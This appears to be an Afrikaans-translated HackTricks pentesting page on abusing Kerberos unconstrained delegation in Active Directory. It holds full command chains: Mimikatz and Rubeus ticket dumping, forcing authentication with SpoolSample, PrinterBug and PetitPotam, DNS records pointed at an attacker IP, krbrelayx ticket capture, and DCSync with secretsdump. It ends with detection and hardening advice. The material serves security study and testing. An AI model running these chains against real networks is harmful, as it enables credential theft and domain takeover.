# <span class="translation-source-anchor" id="unconstrained-delegation"></span>Onbeperkte delegering

{{#include ../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="unconstrained-delegation-1"></span>Onbeperkte delegering

Dit is ’n kenmerk wat ’n domeinadministrateur vir enige **rekenaar** binne die domein kan instel. Wanneer ’n **gebruiker ook al by die rekenaar aanmeld** , word ’n **kopie van die TGT** van daardie gebruiker **binne die TGS gestuur** wat deur die DC verskaf word, **en in die geheue in LSASS gestoor**. As jy dus administrateurvoorregte op die masjien het, sal jy **die kaartjies kan aflaai en jou as die gebruikers kan voordoen** op enige masjien.

As ’n domeinadministrateur dus by ’n rekenaar aanmeld waarop die kenmerk "Onbeperkte delegering" geaktiveer is, en jy plaaslike administrateurvoorregte op daardie masjien het, sal jy die kaartjie kan aflaai en jou enige plek as die domeinadministrateur kan voordoen (voorregte-eskalasie binne die domein).

Jy kan **rekenaarobjekte met hierdie kenmerk vind** deur na te gaan of die [userAccountControl](<https://msdn.microsoft.com/en-us/library/ms680832(v=vs.85).aspx>)-kenmerk [ADS_UF_TRUSTED_FOR_DELEGATION](<https://msdn.microsoft.com/en-us/library/aa772300(v=vs.85).aspx>) bevat. Jy kan dit doen met ’n LDAP-filter van ‘(userAccountControl:1.2.840.113556.1.4.803:=524288)’, wat is wat powerview doen:

```bash
# List unconstrained computers
## Powerview
## A DCs always appear and might be useful to attack a DC from another compromised DC from a different domain (coercing the other DC to authenticate to it)
Get-DomainComputer –Unconstrained –Properties name
Get-DomainUser -LdapFilter '(userAccountControl:1.2.840.113556.1.4.803:=524288)'

## ADSearch
ADSearch.exe --search "(&(objectCategory=computer)(userAccountControl:1.2.840.113556.1.4.803:=524288))" --attributes samaccountname,dnshostname,operatingsystem

# Export tickets with Mimikatz
## Access LSASS memory
privilege::debug
sekurlsa::tickets /export #Recommended way
kerberos::list /export #Another way

# Monitor logins and export new tickets
## Doens't access LSASS memory directly, but uses Windows APIs
Rubeus.exe dump
Rubeus.exe monitor /interval:10 [/filteruser:<username>] #Check every 10s for new TGTs
```

Laai die Administrateur se (of die slagoffer se gebruiker se) kaartjie in die geheue met **Mimikatz** of **Rubeus vir ’n** [**Gee die kaartjie deur**](pass-the-ticket.md).\
Meer inligting: [https://www.harmj0y.net/blog/activedirectory/s4u2pwnage/](https://www.harmj0y.net/blog/activedirectory/s4u2pwnage/)<sup>[[2]](#references)</sup>\
[**Meer inligting oor onbeperkte delegering by ired.team.**](https://ired.team/offensive-security-experiments/active-directory-kerberos-abuse/domain-compromise-via-unrestricted-kerberos-delegation)<sup>[[2]](#references)[[3]](#references)</sup>

### <span class="translation-source-anchor" id="force-authentication"></span>**Dwing verifikasie af**

As ’n aanvaller in staat is om **’n rekenaar wat vir "Onbeperkte Delegering" toegelaat word, te kompromitteer**, hy kon ’n **drukbediener** **om die bos lei** om **outomaties daarteen aan te meld** en sodoende **’n TGT te stoor** in die bediener se geheue.\
Die aanvaller kan dan ’n **kaartjie-deurgee-aanval uitvoer om hom as** die drukbediener se gebruikerrekening voor te doen.

Om ’n drukbediener by enige masjien te laat aanmeld, kan jy [**SpoolSample**](https://github.com/leechristensen/SpoolSample) gebruik:

```bash
.\SpoolSample.exe <printmachine> <unconstrinedmachine>
```

As die TGT van ’n domeinbeheerder afkomstig is, kan jy ’n [**DCSync-aanval**](acl-persistence-abuse/index.html#dcsync) uitvoer en al die hashes van die DC verkry.\
[**Meer inligting oor hierdie aanval by ired.team.**](https://ired.team/offensive-security-experiments/active-directory-kerberos-abuse/domain-compromise-via-dc-print-server-and-kerberos-delegation)<sup>[[10]](#references)</sup>

Vind hier ander maniere om **verifikasie af te dwing:**


{{#ref}}
printers-spooler-service-abuse.md
{{#endref}}

Enige ander dwangmetode wat veroorsaak dat die slagoffer met **Kerberos** by jou gasheer met onbeperkte delegering verifieer, werk ook. In moderne omgewings beteken dit dikwels dat die klassieke PrinterBug-vloeiproses vervang word deur **PetitPotam**, **DFSCoerce**, **ShadowCoerce**, **MS-EVEN** of dwangmetodes wat op **WebClient/WebDAV** gebaseer is, afhangend van watter RPC-koppelvlak bereikbaar is.

### <span class="translation-source-anchor" id="abusing-a-userservice-account-with-unconstrained-delegation"></span>Misbruik van ’n gebruiker-/diensrekening met onbeperkte delegering

Onbeperkte delegering is **nie beperk tot rekenaarobjekte nie**. ’n **gebruiker-/diensrekening** kan ook as `TRUSTED_FOR_DELEGATION` opgestel word. In daardie geval is die praktiese vereiste dat die rekening Kerberos-dienstekaartjies moet ontvang vir ’n **SPN wat dit besit**.

Dit lei tot 2 baie algemene aanvalspaaie:

1. Jy kompromitteer die wagwoord/hash van die **gebruikersrekening** met onbeperkte delegering, en **voeg dan ’n SPN by** dieselfde rekening.
2. Die rekening het reeds een of meer SPN’e, maar een daarvan verwys na ’n **verouderde/ontmantelde gasheernaam**; dit is genoeg om die ontbrekende **DNS A-rekord** te herskep en sodoende die verifikasiestroom te kaap sonder om die SPN-stel te wysig.<sup>[[8]](#references)</sup>

Minimale Linux-werkvloei:

```bash
# 1) Find unconstrained-delegation users and their SPNs
Get-DomainUser -LdapFilter '(userAccountControl:1.2.840.113556.1.4.803:=524288)' -Properties serviceprincipalname | ? {$_.serviceprincipalname}
findDelegation.py -target-domain <DOMAIN_FQDN> <DOMAIN>/<USER>:'<PASS>'

# 2) If needed, add a listener SPN to the compromised unconstrained user
python3 addspn.py -u '<DOMAIN>\\svc_kud' -p '<PASS>' \
  -s 'HOST/kud-listener.<DOMAIN_FQDN>' --target-type samname <DC_IP>

# 3) Make the hostname resolve to your attacker box
python3 dnstool.py -u '<DOMAIN>\\svc_kud' -p '<PASS>' \
  -r 'kud-listener.<DOMAIN_FQDN>' -a add -t A -d <ATTACKER_IP> <DC_IP>

# 4) Start krbrelayx with the unconstrained user's Kerberos material
#    For user accounts, the salt is usually UPPERCASE_REALM + samAccountName
python3 krbrelayx.py --krbsalt '<DOMAIN_FQDN_UPPERCASE>svc_kud' --krbpass '<PASS>' -dc-ip <DC_IP>

# 5) Coerce the DC/target server to authenticate to the SPN you own
python3 printerbug.py '<DOMAIN>/svc_kud:<PASS>'@<DC_FQDN> kud-listener.<DOMAIN_FQDN>
# Or swap the coercion primitive for PetitPotam / DFSCoerce / Coercer if needed

# 6) Reuse the captured ccache for DCSync or lateral movement
KRB5CCNAME=DC1\\$@<DOMAIN_FQDN>_krbtgt@<DOMAIN_FQDN>.ccache \
  secretsdump.py -k -no-pass -just-dc <DOMAIN_FQDN>/ -dc-ip <DC_IP>
```

Notes:

- Dit is veral nuttig wanneer die onbeperkte hoofobjek ’n **diensrekening** is en jy net die aanmeldbesonderhede daarvan het, nie kode-uitvoering op ’n domeingekoppelde gasheer nie.
- As die teikengebruiker reeds ’n **verouderde SPN** het, kan dit minder opsigtelik wees om die ooreenstemmende **DNS-rekord** te herskep as om ’n nuwe SPN in AD te skryf.
- Onlangse Linux-gefokusde aanvalstegnieke gebruik `addspn.py`, `dnstool.py`, `krbrelayx.py` en ’n dwangmeganisme; jy hoef nie ’n Windows-gasheer aan te raak om die ketting te voltooi nie.

### <span class="translation-source-anchor" id="abusing-unconstrained-delegation-with-an-attacker-created-computer"></span>Misbruik van onbeperkte delegering met ’n rekenaar wat deur ’n aanvaller geskep is

Moderne domeine het dikwels `MachineAccountQuota > 0` (standaard 10), wat enige geverifieerde hoofobjek toelaat om tot N rekenaarobjekte te skep. As jy ook die `SeEnableDelegationPrivilege`-tokenreg (of gelykwaardige regte) het, kan jy die nuutgeskepte rekenaar instel om vir onbeperkte delegering vertrou te word en inkomende TGT’s van bevoorregte stelsels oes.<sup>[[1]](#references)</sup>

Hoëvlak-vloeiproses:

1) Skep ’n rekenaar wat jy beheer

```bash
# Impacket addcomputer.py (any authenticated user if MachineAccountQuota > 0)
addcomputer.py -computer-name <FAKEHOST> -computer-pass '<Strong.Passw0rd>' -dc-ip <DC_IP> <DOMAIN>/<USER>:'<PASS>'
```

2) Maak die vals gasheernaam binne die domein oplosbaar

```bash
# krbrelayx dnstool.py - add an A record for the host FQDN to point to your listener IP
python3 dnstool.py -u '<DOMAIN>\\<FAKEHOST>$' -p '<Strong.Passw0rd>' \
  --action add --record <FAKEHOST>.<DOMAIN_FQDN> --type A --data <ATTACKER_IP> \
  -dns-ip <DC_IP> <DC_FQDN>
```

3) Aktiveer onbeperkte delegering op die aanvallerbeheerde rekenaar

```bash
# Requires SeEnableDelegationPrivilege (commonly held by domain admins or delegated admins)
# BloodyAD example
bloodyAD -d <DOMAIN_FQDN> -u <USER> -p '<PASS>' --host <DC_FQDN> add uac '<FAKEHOST>$' -f TRUSTED_FOR_DELEGATION
```

Waarom dit werk: met onbeperkte delegering kas die LSA op ’n rekenaar waarop delegering geaktiveer is, inkomende TGT’s. As jy ’n DC of bevoorregte bediener mislei om by jou vals gasheer te verifieer, word sy masjien-TGT gestoor en kan dit uitgevoer word.

4) Begin krbrelayx in uitvoermodus en berei die Kerberos-materiaal voor

```bash
# Older labs often use RC4/NT hashes, but modern domains frequently negotiate AES for machine accounts.
# Prefer supplying the AES key directly, or derive it from the known password+salt if needed.
python3 krbrelayx.py --aesKey <AES256_KEY> -dc-ip <DC_IP>

# Alternative if you know the password and correct Kerberos salt:
python3 krbrelayx.py --krbpass '<Strong.Passw0rd>' --krbsalt '<CASE_SENSITIVE_SALT>' -dc-ip <DC_IP>
```

5) Dwing verifikasie vanaf die DC/bedieners na jou vals gasheer af

```bash
# netexec (CME fork) coerce_plus module supports multiple coercion vectors
# Common options: METHOD=PrinterBug|PetitPotam|DFSCoerce|MSEven
netexec smb <DC_FQDN> -u '<FAKEHOST>$' -p '<Strong.Passw0rd>' -M coerce_plus -o LISTENER=<FAKEHOST>.<DOMAIN_FQDN> METHOD=PrinterBug
```

krbrelayx sal ccache-lêers stoor wanneer ’n masjien verifieer, byvoorbeeld:

```
Got ticket for DC1$@DOMAIN.TLD [krbtgt@DOMAIN.TLD]
Saving ticket in DC1$@DOMAIN.TLD_krbtgt@DOMAIN.TLD.ccache
```

6) Gebruik die vasgelegde DC-masjien-TGT om DCSync uit te voer

```bash
# Create a krb5.conf for the realm (netexec helper)
netexec smb <DC_FQDN> --generate-krb5-file krb5.conf
sudo tee /etc/krb5.conf < krb5.conf

# Use the saved ccache to DCSync (netexec helper)
KRB5CCNAME=DC1$@DOMAIN.TLD_krbtgt@DOMAIN.TLD.ccache \
  netexec smb <DC_FQDN> --use-kcache --ntds

# Alternatively with Impacket (Kerberos from ccache)
KRB5CCNAME=DC1$@DOMAIN.TLD_krbtgt@DOMAIN.TLD.ccache \
  secretsdump.py -just-dc -k -no-pass <DOMAIN>/ -dc-ip <DC_IP>
```

Notas en vereistes:

- `MachineAccountQuota > 0` maak dit moontlik om rekenaars sonder voorregte te skep; anders het jy uitdruklike regte nodig.
- Om `TRUSTED_FOR_DELEGATION` op ’n rekenaar in te stel, vereis `SeEnableDelegationPrivilege` (of domeinadministrateurregte).
- Maak seker dat naamresolusie na jou vals gasheer werk (DNS A-rekord), sodat die DC dit met sy FQDN kan bereik.
- Dwang vereis ’n geskikte vektor (PrinterBug/MS-RPRN, EFSRPC/PetitPotam, DFSCoerce, MS-EVEN, ens.). Deaktiveer dit indien moontlik op DC’s.
- As die slagofferrekening gemerk is as **"Rekening is sensitief en kan nie gedelegeer word nie"** of ’n lid van **Beskermde gebruikers** is, sal die aangestuurde TGT nie by die dienstkaartjie ingesluit word nie, en daarom sal hierdie ketting nie ’n herbruikbare TGT oplewer nie.<sup>[[9]](#references)</sup>
- As **Credential Guard** op die verifiërende kliënt/bediener geaktiveer is, blokkeer Windows **Kerberos-onbeperkte delegering**, wat kan veroorsaak dat andersins geldige dwangroetes vanuit ’n operateur se perspektief misluk.

Idees vir opsporing en verharding:

- Stel ’n waarskuwing in vir Gebeurtenis-ID 4741 (rekenaarrekening geskep) en 4742/4738 (rekenaar-/gebruikerrekening verander) wanneer UAC `TRUSTED_FOR_DELEGATION` gestel is.
- Monitor vir ongewone DNS A-rekordtoevoegings in die domeinsone.
- Let op vir toenames in 4768/4769 vanaf onverwagte gashere en DC-verifikasies na nie-DC-gashere.
- Beperk `SeEnableDelegationPrivilege` tot ’n minimum stel, stel `MachineAccountQuota=0` waar haalbaar, en deaktiveer Print Spooler op DC’s. Dwing LDAP-ondertekening en kanaalbinding af.

### <span class="translation-source-anchor" id="mitigation"></span>Versagting

- Beperk DA-/Admin-aanmeldings tot spesifieke dienste
- Stel "Rekening is sensitief en kan nie gedelegeer word nie" vir bevoorregte rekeninge.

## <span class="translation-source-anchor" id="references"></span>Verwysings

- [1] [HTB: Delegate — SYSVOL-geloofsbriewe → Geteikende Kerberoast → Onbeperkte delegering → DCSync na DA](https://0xdf.gitlab.io/2025/09/12/htb-delegate.html)
- [2] [harmj0y – S4U2Pwnage](https://www.harmj0y.net/blog/activedirectory/s4u2pwnage/)
- [3] [ired.team – Domeinkompromittering via onbeperkte delegering](https://ired.team/offensive-security-experiments/active-directory-kerberos-abuse/domain-compromise-via-unrestricted-kerberos-delegation)
- [4] [krbrelayx](https://github.com/dirkjanm/krbrelayx)
- [5] [Impacket addcomputer.py](https://github.com/fortra/impacket)
- [6] [BloodyAD](https://github.com/CravateRouge/bloodyAD)
- [7] [netexec (CME-vurk)](https://github.com/Pennyw0rth/NetExec)
- [8] [Praetorian – Onbeperkte delegering in Active Directory](https://www.praetorian.com/blog/unconstrained-delegation-active-directory/)
- [9] [Microsoft Learn – Sekuriteitsgroep Protected Users](https://learn.microsoft.com/en-us/windows-server/security/credentials-protection-and-management/protected-users-security-group)
- [10] [ired.team – Domeinkompromittering via DC-drukbediener en Kerberos-delegering](https://ired.team/offensive-security-experiments/active-directory-kerberos-abuse/domain-compromise-via-dc-print-server-and-kerberos-delegation)

{{#include ../../banners/hacktricks-training.md}}
